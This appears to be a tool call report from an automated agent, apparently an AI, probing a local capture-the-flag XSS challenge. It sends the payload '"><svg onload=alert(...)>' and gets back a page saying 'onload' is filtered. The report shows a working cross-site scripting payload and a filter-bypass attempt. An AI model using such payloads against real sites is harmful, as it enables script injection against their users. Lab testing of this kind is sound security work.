# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: svg_onload_bypass_test
- **Call ID**: 3IcYik4DJrAMwTkF8T0PdfgMJcl

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: solution="><svg onload=alert(/XSS/.source)>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32776/xss25
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32776/xss25)
[info] request packet (306 bytes):
POST /xss25 HTTP/1.1
Host: 127.0.0.1:32776
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 61
Content-Type: application/x-www-form-urlencoded

solution=%22%3E%3Csvg+onload%3Dalert%28%2FXSS%2F.source%29%3E
[info] remote 127.0.0.1:32776 is open
[info] dns: 106ns, connect: 189.413µs, server: 3.665316ms, total: 4.645633ms
[info] response: HTTP/1.0 200 OK (body size: 827)
[info] response packet [size:982] saved to /home/djx/yakit-projects/temp/http-response-295282918.txt
[info] response packet (982 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 04:50:52 GMT
Content-Length: 827


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
